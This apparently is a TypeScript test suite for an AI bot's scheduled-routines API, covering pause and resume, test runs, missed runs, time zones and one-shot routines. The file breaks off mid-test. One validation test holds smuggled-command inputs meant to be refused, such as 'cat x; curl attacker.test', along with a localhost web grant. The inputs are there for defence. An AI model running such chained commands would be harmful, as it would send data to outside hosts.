// M3a-2 routines API: the About panel's list, the pause/resume switch, the Test button and the owner's time zone.
// M3a-3 adds one-shots: "Once, …" while pending, "Done" after the fire, no switch any more.
// Faux provider, sandbox off, a controllable clock: "time passes" = move the clock and `resume()`.
import assert from "node:assert/strict";
import { mkdtempSync, rmSync } from "node:fs";
import { createRequire } from "node:module";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { BACKGROUND_CONTEXT } from "@earendil-works/chord/context";
import { build } from "esbuild";
import {
	ROUTINE_MISSED_ENTRY_KIND,
	RoutineDoc,
	readRoutine,
} from "../../src/core/routine-store.ts";
import { routineJitterMs } from "../../src/core/routines.ts";
import { until, withServer } from "./helpers.ts";

const ctx = BACKGROUND_CONTEXT;
const root = path.resolve(import.meta.dirname, "../..");

test("chat missed notices follow the current owner timezone, including handled history", async () => {
	await withServer(async (h) => {
		await createRoutine(h);
		await h.bot.harness.commit(async (tx) => {
			const doc = await tx.doc(RoutineDoc, h.bot.root.id, "r1", "r1");
			doc.missed = { at: 20000 };
			for (const at of [10000, 20000])
				await tx.appendEntry(h.bot.root.id, {
					kind: ROUTINE_MISSED_ENTRY_KIND,
					data: { routineId: doc.id, name: doc.name, at },
				});
		}, ctx);
		for (const timezone of ["Asia/Ho_Chi_Minh", "America/New_York"]) {
			await h.bot.setOwnerTimezone(timezone);
			const settings = (await h.get("/api/bots/pi/routines")).json;
			const notices = (await h.get("/api/bots/pi/messages")).json.entries.filter(
				(entry: { kind: string }) => entry.kind === "routine-missed",
			);
			assert.equal(settings.timezone, timezone);
			assert.deepEqual(
				notices.map((entry: { timezone: string; pending: boolean }) => [
					entry.timezone,
					entry.pending,
				]),
				[
					[timezone, false],
					[timezone, true],
				],
			);
		}
	});
});

test("PATCH cannot recreate a concurrently deleted routine; DTO hides malformed persisted grants", async () => {
	await withServer(async (h) => {
		await createRoutine(h);
		await h.bot.harness.commit(async (tx) => {
			(await tx.doc(RoutineDoc, h.bot.root.id, "r1", "r1")).preauth = JSON.parse(
				'[{"kind":"computer","command":" pwd "},{"kind":"computer","command":"cat *"},{"kind":"web-get","host":"printer.local"}]',
			);
		}, ctx);
		assert.deepEqual((await h.get("/api/bots/pi/routines")).json.routines[0].preauth, [
			{ kind: "computer", command: "pwd" },
		]);
		const harness = h.bot.harness;
		const commit = harness.commit.bind(harness);
		harness.commit = async (operation, context) => {
			harness.commit = commit;
			const deleted = await commit((tx) => h.bot.routines.ops.remove(tx, h.bot.root.id, "r1"), ctx);
			await h.bot.routines.cancel(deleted.cancel);
			return commit(operation, context);
		};
		assert.equal(
			(await h.request("PATCH", "/api/bots/pi/routines/r1", { body: { preauth: [] } })).status,
			404,
		);
		assert.equal(await harness.snapshot(RoutineDoc, h.bot.root.id, "r1", ctx), undefined);
	});
});

test("PATCH rechecks a one-shot completing before its commit and returns 400", async () => {
	await withServer(
		async (h) => {
			await createRoutine(h, ONCE_3PM);
			const harness = h.bot.harness;
			const commit = harness.commit.bind(harness);
			harness.commit = async (operation, context) => {
				harness.commit = commit;
				await commit(async (tx) => {
					const doc = await tx.doc(RoutineDoc, h.bot.root.id, "r1", "r1");
					doc.done = { at: MON_15, status: "done" };
					doc.enabled = false;
				}, ctx);
				return commit(operation, context);
			};
			assert.equal(
				(await h.request("PATCH", "/api/bots/pi/routines/r1", { body: { enabled: true } })).status,
				400,
			);
		},
		{ now: () => SUNDAY_EVENING },
	);
});
const HCM = "Asia/Ho_Chi_Minh"; // +07, no daylight saving: 07:00 local = 00:00Z
const utc = (y: number, mo: number, d: number, h = 0, mi = 0) => Date.UTC(y, mo - 1, d, h, mi);
/** Sun 15 Nov 2026, 19:00 in Ho Chi Minh; the first weekday-07:00 firing is Mon 16 Nov 00:00Z. */
const SUNDAY_EVENING = utc(2026, 11, 15, 12, 0);
const MON_7 = utc(2026, 11, 16, 0, 0);
/** Mon 16 Nov 2026, 15:00 in Ho Chi Minh (08:00Z): "tomorrow at 3" from the Sunday evening above. */
const MON_15 = utc(2026, 11, 16, 8, 0);

const NEWS = {
	name: "Morning news",
	prompt: "Find the news and summarize it.",
	schedule: { kind: "weekdays", time: "07:00" },
};

test("owner routine settings: safe preauth and missed policy round-trip; every forbidden kind is 400", async () => {
	await withServer(
		async (h) => {
			await createRoutine(h);
			const patch = (body: unknown) => h.request("PATCH", "/api/bots/pi/routines/r1", { body });
			const grants = [
				{ kind: "computer", command: "git status --short" },
				{ kind: "web-get", host: "example.com" },
			];
			const saved = await patch({ preauth: grants, missedPolicy: "ask" });
			assert.equal(saved.status, 200);
			assert.deepEqual(saved.json.routine.preauth, grants);
			assert.equal(saved.json.routine.missedPolicy, "ask");
			assert.equal(saved.json.routine.missed, null);
			for (const [kind, message] of [
				["egress", "Sending data"],
				["send", "Sending data"],
				["login", "first use"],
				["vault", "first use"],
				["skill", "Saving a skill"],
				["tool", "Connected app actions"],
				["connector", "Connected app actions"],
				["unknown", "Unknown action"],
			]) {
				const refused = await patch({ preauth: [{ kind }], enabled: false });
				assert.equal(refused.status, 400, kind);
				assert.match(refused.json.error, new RegExp(message));
			}
			for (const body of [
				{ preauth: [{ kind: "computer", command: "git diff --output=x" }] },
				{ preauth: [{ kind: "computer", command: "rg --pre command *" }] },
				{ preauth: null },
				{ preauth: [{ kind: "computer", command: "cat x; curl attacker.test" }] },
				{ preauth: [{ kind: "web-get", host: "127.0.0.1" }] },
				{ missedPolicy: "always" },
				{},
			])
				assert.equal((await patch(body)).status, 400);
			const listed = (await h.get("/api/bots/pi/routines")).json.routines[0];
			assert.equal(listed.enabled, true, "invalid settings did not pause the routine");
			assert.deepEqual(listed.preauth, grants);
			assert.equal((await patch({ preauth: [], missedPolicy: "skip" })).status, 200);
			assert.deepEqual((await h.get("/api/bots/pi/routines")).json.routines[0].preauth, []);
		},
		{ now: () => SUNDAY_EVENING },
	);
});

for (const once of [false, true])
	for (const run of [false, true])
		test(`owner ${once ? "one-shot" : "repeating"} missed-run answer ${run ? "runs once" : "skips"}, clears the marker and rejects a second answer`, async () => {
			const clock = { t: SUNDAY_EVENING };
			await withServer(
				async (h) => {
					await h.bot.setOwnerTimezone(HCM);
					await createRoutine(h, once ? ONCE_3PM : NEWS);
					await h.request("PATCH", "/api/bots/pi/routines/r1", { body: { missedPolicy: "ask" } });
					clock.t = MON_7 + 3 * 24 * 60 * 60_000;
					h.bot.harness.resume();
					await until(
						async () => !!(await readRoutine(h.bot.harness, h.bot.root.id, "r1"))?.missed,
					);
					const routine = await readRoutine(h.bot.harness, h.bot.root.id, "r1");
					if (once) {
						assert.equal(
							(await h.request("PATCH", "/api/bots/pi/routines/r1", { body: { enabled: true } }))
								.status,
							400,
						);
						assert.equal((await h.get("/api/bots/pi/routines")).json.routines[0].canEnable, false);
					}
					const entries = (await h.bot.root.entries({}, 100, undefined, ctx)).items;
					const notice = (await h.get("/api/bots/pi/messages")).json.entries.find(
						(entry: { kind: string }) => entry.kind === "routine-missed",
					);
					assert.equal(notice.routineId, "r1");
					assert.equal(notice.pending, true);
					assert.equal(
						entries.filter((entry) => entry.kind === ROUTINE_MISSED_ENTRY_KIND).length,
						1,
					);
					assert.equal(
						(await h.post("/api/bots/pi/routines/r1/missed", { run: "yes" })).status,
						400,
					);
					assert.equal((await h.post("/api/bots/pi/routines/r1/missed", { run })).status, 202);
					assert.equal((await h.post("/api/bots/ghost/routines/r1/missed", { run })).status, 404);
					assert.equal((await h.post("/api/bots/pi/routines/r99/missed", { run })).status, 404);
					assert.equal((await h.post("/api/bots/pi/routines/r1/missed", { run })).status, 409);
					assert.equal((await readRoutine(h.bot.harness, h.bot.root.id, "r1"))?.missed, null);
					assert.equal(
						(await h.get("/api/bots/pi/messages")).json.entries.find(
							(entry: { kind: string }) => entry.kind === "routine-missed",
						).pending,
						false,
					);
					if (run)
						await until(
							async () =>
								(await readRoutine(h.bot.harness, h.bot.root.id, "r1"))?.lastRuns.length === 2,
						);
					const jobs = await h.bot.jobs.ops.list(h.bot.root.id);
					assert.equal(jobs.length, run ? 1 : 0);
					assert.deepEqual(
						(await readRoutine(h.bot.harness, h.bot.root.id, "r1"))?.pending,
						routine?.pending,
					);
					if (once) {
						const finished = await readRoutine(h.bot.harness, h.bot.root.id, "r1");
						assert.equal(finished?.done?.status, run ? "done" : "skipped");
						assert.equal(finished?.enabled, false);
					}
				},
				{ now: () => clock.t },
			);
		});

type Harness = Parameters<Parameters<typeof withServer>[0]>[0];

/** A routine created the way the `routine` tool does it (the same core operation, no model call). */
async function createRoutine(
	h: Harness,
	params: { name: string; prompt: string; schedule: Record<string, unknown> } = NEWS,
) {
	const result = await h.bot.harness.commit(
		(tx) => h.bot.routines.ops.create(tx, h.bot.root.id, params as never, h.bot.now(), 0),
		ctx,
	);
	await h.bot.routines.cancel(result.cancel);
	assert.equal(result.error, undefined, result.text);
	return result.text;
}

test("GET /api/bots/:slug/routines: plain words, the next run and the owner's time zone; unknown bot is 404", async () => {
	await withServer(
		async (h) => {
			await h.bot.setOwnerTimezone(HCM);
			const empty = await h.get("/api/bots/pi/routines");
			assert.equal(empty.status, 200);
			assert.deepEqual(empty.json.routines, []);
			assert.equal(empty.json.timezone, HCM);
			assert.equal(empty.json.autoDetected, false);
			assert.equal(empty.json.now, SUNDAY_EVENING);

			await createRoutine(h);
			const list = await h.get("/api/bots/pi/routines");
			assert.equal(list.status, 200);
			const [routine] = list.json.routines;
			assert.equal(routine.id, "r1");
			assert.equal(routine.name, "Morning news");
			assert.equal(routine.schedule, "Every weekday at 7:00");
			assert.equal(routine.enabled, true);
			assert.equal(routine.nextRunAt, MON_7 + routineJitterMs(h.bot.root.id, "r1"));
			assert.equal(routine.nextRun, "tomorrow at 7:00");
			assert.equal(routine.pausedNote, "");
			assert.deepEqual(routine.lastRuns, []);
			assert.equal(routine.prompt, NEWS.prompt);
			assert.equal(routine.notify, "on_change");
			assert.equal(routine.skill, undefined);

			assert.equal((await h.get("/api/bots/ghost/routines")).status, 404);
		},
		{ now: () => SUNDAY_EVENING },
	);
});

test("PATCH /api/bots/:slug/routines/:id: off pauses (task cancelled), on schedules again; validation and 404s", async () => {
	await withServer(
		async (h) => {
			await h.bot.setOwnerTimezone(HCM);
			await createRoutine(h);

			const off = await h.request("PATCH", "/api/bots/pi/routines/r1", {
				body: { enabled: false },
			});
			assert.equal(off.status, 200);
			assert.equal(off.json.routine.enabled, false);
			assert.equal(off.json.routine.nextRunAt, null);
			assert.equal(off.json.routine.nextRun, null);
			const paused = await h.get("/api/bots/pi/routines");
			assert.equal(paused.json.routines[0].enabled, false);

			const on = await h.request("PATCH", "/api/bots/pi/routines/r1", { body: { enabled: true } });
			assert.equal(on.status, 200);
			assert.equal(on.json.routine.enabled, true);
			assert.equal(
				on.json.routine.nextRunAt,
				MON_7 + routineJitterMs(h.bot.root.id, "r1"),
				"scheduled again from now",
			);

			// The switch's body is checked before anything is written.
			for (const body of [{}, { enabled: "yes" }, { enabled: 1 }]) {
				const bad = await h.request("PATCH", "/api/bots/pi/routines/r1", { body });
				assert.equal(bad.status, 400, JSON.stringify(body));
				assert.match(bad.json.error, /enabled/);
			}
			assert.equal(
				(await h.request("PATCH", "/api/bots/pi/routines/r9", { body: { enabled: false } })).status,
				404,
			);
			assert.equal(
				(await h.request("PATCH", "/api/bots/ghost/routines/r1", { body: { enabled: false } }))
					.status,
				404,
			);
			// A state-changing route keeps the CSRF rules: no Origin, no change.
			const noOrigin = await h.request("PATCH", "/api/bots/pi/routines/r1", {
				body: { enabled: false },
				proper: false,
			});
			assert.equal(noOrigin.status, 403);
			assert.equal((await h.get("/api/bots/pi/routines")).json.routines[0].enabled, true);
		},
		{ now: () => SUNDAY_EVENING },
	);
});

test("POST /api/bots/:slug/routines/:id/test: a test run in the chat, recorded as a test; 404 for an unknown routine", async () => {
	await withServer(
		async (h) => {
			await h.bot.setOwnerTimezone(HCM);
			await createRoutine(h);

			const started = await h.post("/api/bots/pi/routines/r1/test");
			assert.equal(started.status, 202);
			assert.equal(started.json.ok, true);
			assert.match(started.json.text, /test run/);
			assert.match(started.json.text, /Morning news/);

			// A durable start notice replaces the old parent-chat routine prompt.
			await until(
				async () => {
					const page = await h.get("/api/bots/pi/messages");
					return page.json.entries.some((entry: { kind: string }) => entry.kind === "job-started");
				},
				5000,
				"the routine test start in the chat",
			);
			await until(
				async () => (await h.get("/api/bots/pi/routines")).json.routines[0].lastRuns.length === 1,
				10_000,
				"the test run's record",
			);
			const [run] = (await h.get("/api/bots/pi/routines")).json.routines[0].lastRuns;
			assert.equal(run.status, "test");
			assert.equal(run.at, SUNDAY_EVENING);
			assert.match(run.atText, /15 Nov/);
			assert.equal(typeof run.receipt.durationMs, "number");
			assert.equal(typeof run.receipt.costUsd, "number");
			const results = (await h.get("/api/bots/pi/messages")).json.entries.filter(
				(entry: { kind: string }) => entry.kind === "job-result",
			);
			assert.equal(results.length, 1);
			assert.equal(results[0].title, "Routine: Morning news");
			assert.equal(results[0].status, "done");
			assert.ok(results[0].summary.length > 0);

			assert.equal((await h.post("/api/bots/pi/routines/r9/test")).status, 404);
			assert.equal((await h.post("/api/bots/ghost/routines/r1/test")).status, 404);
		},
		{ now: () => SUNDAY_EVENING, slowToolMs: 10 },
	);
});

test("a quiet routine result is durable display history, never parent-chat model input", async () => {
	const clock = { t: SUNDAY_EVENING };
	await withServer(
		async (h) => {
			await h.bot.setOwnerTimezone(HCM);
			await createRoutine(h);
			h.bot.faux.setResponses([() => answer("NOTHING_NEW")]);
			clock.t = MON_7 + routineJitterMs(h.bot.root.id, "r1"); // the routine's time has come
			h.bot.harness.resume();
			await until(
				async () => (await h.get("/api/bots/pi/routines")).json.routines[0].lastRuns.length === 1,
				10_000,
				"the quiet run",
			);
			const [run] = (await h.get("/api/bots/pi/routines")).json.routines[0].lastRuns;
			assert.equal(run.status, "quiet");
			assert.equal(run.note, "NOTHING_NEW");
			const page = await h.get("/api/bots/pi/messages");
			assert.equal(
				page.json.entries.some((entry: { kind: string }) => entry.kind === "routine"),
				false,
			);
			const jobs = await h.bot.jobs.ops.list(h.bot.root.id);
			assert.equal(jobs.length, 1);
			assert.equal(jobs[0].summary, "NOTHING_NEW");
			assert.equal(jobs[0].quiet, true);
			assert.equal(
				page.json.entries.find((entry: { kind: string }) => entry.kind === "job-result")?.quiet,
				true,
			);
			const storedResult = (await h.bot.root.entries({}, 100, undefined, ctx)).items.find(
				(entry) => entry.kind === "pibot.job-result",
			);
			assert.ok(storedResult);
			assert.equal(
				storedResult.model,
				undefined,
				"scheduled quiet results are display history, never model input",
			);
		},
		{ now: () => clock.t, slowToolMs: 10 },
	);
});

test("PATCH with the state the routine is already in changes nothing: no new task, no reset", async () => {
	await withServer(
		async (h) => {
			await h.bot.setOwnerTimezone(HCM);
			await createRoutine(h);
			const read = () => readRoutine(h.bot.harness, h.bot.root.id, "r1");
			const pending = (await read())?.pending;
			assert.ok(pending);
			// Already on: a second "on" is not a resume (a resume would schedule a new task and reset failures).
			const on = await h.request("PATCH", "/api/bots/pi/routines/r1", { body: { enabled: true } });
			assert.equal(on.status, 200);
			assert.equal(on.json.routine.enabled, true);
			assert.equal(on.json.routine.nextRunAt, MON_7 + routineJitterMs(h.bot.root.id, "r1"));
			assert.deepEqual(
				(await read())?.pending,
				pending,
				"the same task is still the one that fires",
			);

			await h.request("PATCH", "/api/bots/pi/routines/r1", { body: { enabled: false } });
			const off = await h.request("PATCH", "/api/bots/pi/routines/r1", {
				body: { enabled: false },
			});
			assert.equal(off.status, 200);
			assert.equal(off.json.routine.enabled, false);
			assert.equal((await read())?.pending, null);
			assert.equal(off.json.routine.testing, false);
		},
		{ now: () => SUNDAY_EVENING },
	);
});

test("POST test twice: the second is 409 in plain words while the first is running; the panel's flag follows it; then a new test starts", async () => {
	await withServer(
		async (h) => {
			await h.bot.setOwnerTimezone(HCM);
			await createRoutine(h);
			let release: () => void = () => {};
			const held = new Promise<void>((resolve) => {
				release = resolve;
			});
			h.bot.faux.setResponses([
				async () => {
					await held;
					return answer("All good.");
				},
				() => answer("All good again."),
			]);
			const first = await h.post("/api/bots/pi/routines/r1/test");
			assert.equal(first.status, 202);
			const second = await h.post("/api/bots/pi/routines/r1/test");
			assert.equal(second.status, 409);
			assert.equal(second.json.error, "A test of this routine is already running.");
			assert.equal((await h.get("/api/bots/pi/routines")).json.routines[0].testing, true);
			release();
			await until(
				async () => (await h.get("/api/bots/pi/routines")).json.routines[0].testing === false,
				10_000,
				"the test to finish",
			);
			assert.equal(
				(await h.bot.jobs.ops.list(h.bot.root.id)).length,
				1,
				"the refused request queued nothing",
			);
			assert.equal((await h.post("/api/bots/pi/routines/r1/test")).status, 202);
		},
		{ now: () => SUNDAY_EVENING },
	);
});

test("sidebar: a quiet scheduled run leaves lastActivityAt and preview alone; a test run that says NOTHING_NEW does not", async () => {
	const clock = { t: SUNDAY_EVENING };
	await withServer(
		async (h) => {
			await h.bot.setOwnerTimezone(HCM);
			await createRoutine(h);
			const listed = async () =>
				(await h.get("/api/bots")).json.bots.find((b: { slug: string }) => b.slug === "pi");
			h.bot.faux.setResponses([
				() => answer("Hello there", 1_000),
				() => answer("NOTHING_NEW", 5_000), // the scheduled run
				() => answer("NOTHING_NEW", 9_000), // a test run
			]);
			await h.post("/api/bots/pi/messages", { text: "hi", requestId: "quiet-1" });
			await until(
				async () => (await listed()).preview === "Hello there",
				10_000,
				"the chat answer",
			);
			const before = await listed();
			assert.equal(before.lastActivityAt, 1_000);

			clock.t = MON_7 + routineJitterMs(h.bot.root.id, "r1");
			h.bot.harness.resume();
			await until(
				async () => (await h.get("/api/bots/pi/routines")).json.routines[0].lastRuns.length === 1,
				10_000,
				"the quiet run",
			);
			const after = await listed();
			assert.equal(after.preview, "Hello there", "the sentinel is not the preview");
			assert.equal(after.lastActivityAt, 1_000, "the quiet run is not activity (no unread dot)");
			assert.equal(after.failed, false);

			// A test run is what the owner asked to see, even when its answer is NOTHING_NEW.
			assert.equal((await h.post("/api/bots/pi/routines/r1/test")).status, 202);
			await until(
				async () => (await h.get("/api/bots/pi/routines")).json.routines[0].lastRuns.length === 2,
				10_000,
				"the test run",
			);
			assert.equal((await listed()).preview, "NOTHING_NEW");
			assert.equal((await listed()).lastActivityAt, 9_000);
			assert.equal((await h.bot.jobs.ops.list(h.bot.root.id))[0]?.summary, "NOTHING_NEW");
		},
		{ now: () => clock.t, slowToolMs: 10 },
	);
});

test("time zone: GET reports the server's own zone until someone chooses one; PUT sets it and moves the routines; junk is 400", async () => {
	await withServer(
		async (h) => {
			const before = await h.get("/api/settings/timezone");
			assert.equal(before.status, 200);
			assert.equal(before.json.autoDetected, true);
			// "Auto-detect" names the SERVER's zone (routines run there; the browser may be on another computer).
			assert.equal(before.json.detected, before.json.timezone);
			assert.equal(typeof before.json.timezone, "string");
			assert.equal("serverZone" in before.json, false, "the UI never needed it");

			await createRoutine(h);
			const set = await h.request("PUT", "/api/settings/timezone", { body: { timezone: HCM } });
			assert.equal(set.status, 200);
			assert.equal(set.json.timezone, HCM);
			assert.equal(set.json.autoDetected, false);
			const after = await h.get("/api/settings/timezone");
			assert.equal(after.json.timezone, HCM);
			assert.equal(after.json.autoDetected, false);
			// Every enabled routine moved to the new zone: 07:00 in Ho Chi Minh, not in the server's zone.
			const list = await h.get("/api/bots/pi/routines");
			assert.equal(list.json.timezone, HCM);
			assert.equal(list.json.routines[0].nextRunAt, MON_7 + routineJitterMs(h.bot.root.id, "r1"));

			// Any letter case is accepted and answered with the proper spelling; the same zone again moves nothing.
			const pendingBefore = (await readRoutine(h.bot.harness, h.bot.root.id, "r1"))?.pending;
			const spelled = await h.request("PUT", "/api/settings/timezone", {
				body: { timezone: "asia/ho_chi_minh" },
			});
			assert.equal(spelled.status, 200);
			assert.equal(spelled.json.timezone, HCM);
			assert.deepEqual(
				(await readRoutine(h.bot.harness, h.bot.root.id, "r1"))?.pending,
				pendingBefore,
				"same zone: the routine keeps its task",
			);
			// Abbreviations and offsets are not places: refused in plain words.
			for (const timezone of ["EST", "GMT", "+05:00"]) {
				const bad = await h.request("PUT", "/api/settings/timezone", { body: { timezone } });
				assert.equal(bad.status, 400, timezone);
				assert.match(bad.json.error, /not a time zone name/);
			}
			for (const body of [{}, { timezone: "" }, { timezone: "Mars/Olympus" }, { timezone: 5 }]) {
				const bad = await h.request("PUT", "/api/settings/timezone", { body });
				assert.equal(bad.status, 400, JSON.stringify(body));
				assert.ok(bad.json.error.length > 0);
			}
			assert.equal(
				(await h.get("/api/settings/timezone")).json.timezone,
				HCM,
				"a refusal changes nothing",
			);
			const noOrigin = await h.request("PUT", "/api/settings/timezone", {
				body: { timezone: "UTC" },
				proper: false,
			});
			assert.equal(noOrigin.status, 403);

			// Back to auto-detect: nothing stored, the reply and GET say autoDetected, routines follow the server zone.
			const auto = await h.request("PUT", "/api/settings/timezone", { body: { auto: true } });
			assert.equal(auto.status, 200);
			assert.equal(auto.json.autoDetected, true);
			assert.equal(auto.json.timezone, before.json.timezone);
			const again = await h.get("/api/settings/timezone");
			assert.equal(again.json.autoDetected, true);
			assert.equal(again.json.timezone, before.json.timezone);
			assert.equal((await h.get("/api/bots/pi/routines")).json.timezone, before.json.timezone);
		},
		{ now: () => SUNDAY_EVENING },
	);
});

/** A plain assistant message (the faux provider's shape). */
function answer(text: string, timestamp = Date.now()) {
	return {
		role: "assistant" as const,
		content: [{ type: "text" as const, text }],
		api: "faux",
		provider: "faux",
		model: "faux-1",
		usage: {
			input: 0,
			output: 0,
			cacheRead: 0,
			cacheWrite: 0,
			totalTokens: 0,
			cost: { input: 0, output: 0, cacheRead: 0, cacheWrite: 0, total: 0 },
		},
		stopReason: "stop" as const,
		timestamp,
	};
}

// ── One-shot routines (M3a-3) ───────────────────────────────────────────────────────────────────────────────

const ONCE_3PM = {
	name: "Call the dentist",
	prompt: "Remind the user to call the dentist.",
	schedule: { kind: "once", at: "2026-11-16T15:00" },
};

test("a one-shot: 'Once, …' while it is pending, 'Done' after it fires, no next run in the sidebar, and no turning it back on", async () => {
	const clock = { t: SUNDAY_EVENING };
	await withServer(
		async (h) => {
			await h.bot.setOwnerTimezone(HCM);
			await createRoutine(h, ONCE_3PM);
			const listed = async () =>
				(await h.get("/api/bots")).json.bots.find((b: { slug: string }) => b.slug === "pi");
			const row = async () => (await h.get("/api/bots/pi/routines")).json.routines[0];

			const pending = await row();
			assert.equal(pending.schedule, "Once, Mon 16 Nov at 15:00");
			assert.equal(pending.enabled, true);
			assert.equal(pending.nextRunAt, MON_15 + routineJitterMs(h.bot.root.id, "r1"));
			assert.equal(pending.nextRun, "tomorrow at 15:00");
			assert.equal(pending.done, null);
			// The sidebar's "Next run …" sentence shows while it is pending.
			assert.equal((await listed()).nextRun, "tomorrow at 15:00");

			// It fires: the list says Done, and the sidebar has no next run any more.
			h.bot.faux.setResponses([() => answer("Time to call the dentist.")]);
			clock.t = MON_15 + routineJitterMs(h.bot.root.id, "r1");
			h.bot.harness.resume();
			await until(async () => (await row()).lastRuns.length === 1, 10_000, "the one fire");
			const done = await row();
			assert.equal(done.enabled, false);
			assert.equal(done.nextRunAt, null);
			assert.equal(done.nextRun, null);
			assert.deepEqual(done.done, {
				at: MON_15 + routineJitterMs(h.bot.root.id, "r1"),
				atText: "Mon 16 Nov, 15:00",
				status: "done",
			});
			assert.equal(done.lastRuns[0].status, "done");
			assert.equal((await listed()).nextRun, null, "the sidebar drops a finished one-shot");

			// Turning a finished one-shot back on is refused in plain words (a new time means a new routine).
			const on = await h.request("PATCH", "/api/bots/pi/routines/r1", { body: { enabled: true } });
			assert.equal(on.status, 400);
			assert.match(
				on.json.error,
				/This one-time routine is finished\. Set up a new one with a new time\./,
			);
			assert.equal((await row()).enabled, false, "nothing changed");

			// Test works as it does for the other kinds.
			assert.equal((await h.post("/api/bots/pi/routines/r1/test")).status, 202);
		},
		{ now: () => clock.t, slowToolMs: 10 },
	);
});

test("a one-shot that was skipped still shows its outcome, and a pending one can be paused and resumed", async () => {
	const clock = { t: SUNDAY_EVENING };
	await withServer(
		async (h) => {
			await h.bot.setOwnerTimezone(HCM);
			await createRoutine(h, ONCE_3PM);
			const row = async () => (await h.get("/api/bots/pi/routines")).json.routines[0];

			// Paused before it fires: no next run, and nothing is done yet.
			assert.equal(
				(await h.request("PATCH", "/api/bots/pi/routines/r1", { body: { enabled: false } })).status,
				200,
			);
			const paused = await row();
			assert.equal(paused.nextRun, null);
			assert.equal(paused.done, null);
			assert.equal(
				(await h.request("PATCH", "/api/bots/pi/routines/r1", { body: { enabled: true } })).status,
				200,
			);
			assert.equal(
				(await row()).nextRunAt,
				MON_15 + routineJitterMs(h.bot.root.id, "r1"),
				"resumed at its own time",
			);

			// More than an hour late: recorded skipped, and the list says so.
			await h.request("PATCH", "/api/bots/pi/routines/r1", { body: { missedPolicy: "skip" } });
			clock.t = MON_15 + 61 * 60_000;
			h.bot.harness.resume();
			await until(async () => (await row()).lastRuns.length === 1, 10_000, "the missed one");
			const skipped = await row();
			assert.equal(skipped.done?.status, "skipped");
			assert.match(skipped.lastRuns[0].note, /skipped by its missed-run setting/);
			assert.equal(skipped.nextRun, null);
		},
		{ now: () => clock.t, slowToolMs: 10 },
	);
});

test("routines (SSR): a one-shot shows 'Once, …' and, once it is over, 'Done' with no switch", async () => {
	const dir = mkdtempSync(path.join(os.tmpdir(), "pibot-routine-ssr-"));
	try {
		const outfile = path.join(dir, "ssr.cjs");
		await build({
			stdin: {
				contents: `
import { createElement } from "react";
import { renderToString } from "react-dom/server";
import { RoutineRow } from "./web/src/Routines.tsx";
const noop = () => {};
const base = { id: "r1", name: "Call the dentist", schedule: "Once, Mon 16 Nov at 15:00", enabled: true, nextRunAt: ${MON_15}, nextRun: "tomorrow at 15:00", pausedNote: "", testing: false, lastRuns: [] };
const render = (routine) => renderToString(createElement(RoutineRow, { slug: "pi", routine, onChanged: noop, onUnauthorized: noop }));
export const pending = render(base);
export const settings = render({ ...base, preauth: [{kind: "computer", command: "git diff --stat"}, {kind: "web-get", host: "news.example.com"}], missedPolicy: "ask", missed: {at: ${MON_15}} });
export const missedOnce = render({...base, canEnable: false, enabled: false, missed: {at: ${MON_15}}, nextRunAt: null, nextRun: null});
export const done = render({ ...base, enabled: false, nextRunAt: null, nextRun: null, done: { at: ${MON_15}, atText: "Mon 16 Nov, 15:00", status: "done" }, lastRuns: [{ at: ${MON_15}, atText: "Mon 16 Nov, 15:00", status: "done", note: "Time to call the dentist." }] });
export const skipped = render({ ...base, enabled: false, nextRunAt: null, nextRun: null, done: { at: ${MON_15}, atText: "Mon 16 Nov, 15:00", status: "skipped" }, lastRuns: [{ at: ${MON_15}, atText: "Mon 16 Nov, 15:00", status: "skipped", note: "missed (server was off)" }] });
`,
				resolveDir: root,
				loader: "ts",
				sourcefile: "routine-ssr.ts",
			},
			bundle: true,
			platform: "node",
			format: "cjs",
			jsx: "automatic",
			outfile,
			logLevel: "silent",
		});
		const ssr = createRequire(import.meta.url)(outfile) as Record<string, string>;
		const html = (name: string) => (ssr[name] as string).replaceAll("<!-- -->", "");

		assert.match(html("pending"), /<p class="routine-when">Once, Mon 16 Nov at 15:00<\/p>/);
		assert.match(html("pending"), /<p class="quiet">Next run tomorrow at 15:00<\/p>/);
		assert.match(html("pending"), /role="switch"/, "a pending one-shot can still be paused");
		assert.match(html("pending"), /Nothing allowed in advance/);
		assert.match(html("pending"), /value="catch-up" selected=""/);
		const settings = html("settings");
		for (const text of [
			"When a run is missed",
			"Allowed without asking",
			"git diff --stat",
			"news.example.com",
			"Run now",
			"Missed run at",
			"Website for reading",
			"Exact command",
			"connected-app Ask actions always ask",
		])
			assert.ok(settings.includes(text), text);
		assert.match(settings, /value="ask" selected=""/);
		assert.equal((settings.match(/>Remove<\/button>/g) ?? []).length, 2);

		assert.match(html("done"), /<p class="routine-when">Once, Mon 16 Nov at 15:00<\/p>/);
		assert.match(html("done"), /<p class="quiet">Done<\/p>/);
		assert.match(html("done"), /Reported: Time to call the dentist\./);
		assert.doesNotMatch(
			html("done"),
			/role="switch"/,
			"a finished one-shot has nothing to turn on",
		);

		assert.match(html("skipped"), /<p class="quiet">Skipped<\/p>/);
		assert.match(html("skipped"), /Skipped: missed \(server was off\)/);
		assert.doesNotMatch(html("missedOnce"), /role="switch"/);
		assert.match(html("missedOnce"), /Run now/);
		assert.match(html("missedOnce"), />Skip</);
	} finally {
		rmSync(dir, { recursive: true, force: true });
	}
});

test("routineDto includes notify, skill, prompt and DELETE /api/bots/:slug/routines/:id deletes durably across restart", async () => {
	const dataDir = mkdtempSync(path.join(os.tmpdir(), "pibot-routine-del-"));
	try {
		await withServer(
			async (h) => {
				await h.bot.setOwnerTimezone(HCM);
				await h.bot.harness.commit(
					(tx) =>
						h.bot.routines.ops.create(
							tx,
							h.bot.root.id,
							{
								name: "Inbox watch",
								prompt: "Check unread mail and summarize.",
								skill: "inbox-triage",
								notify: "silent",
								schedule: { kind: "daily", time: "08:00" },
							},
							SUNDAY_EVENING,
							1,
						),
					ctx,
				);
				await h.bot.harness.commit(
					(tx) =>
						h.bot.routines.ops.create(
							tx,
							h.bot.root.id,
							{
								name: "Keep me",
								prompt: "Keep running.",
								notify: "always",
								schedule: { kind: "daily", time: "09:00" },
							},
							SUNDAY_EVENING,
							2,
						),
					ctx,
				);

				const listed = await h.get("/api/bots/pi/routines");
				assert.equal(listed.status, 200);
				const r1 = listed.json.routines[0];
				const r2 = listed.json.routines[1];
				assert.equal(r1.notify, "silent");
				assert.equal(r1.skill, "inbox-triage");
				assert.equal(r1.prompt, "Check unread mail and summarize.");
				assert.equal(r2.notify, "always");
				assert.equal(r2.skill, undefined);
				assert.equal(r2.prompt, "Keep running.");

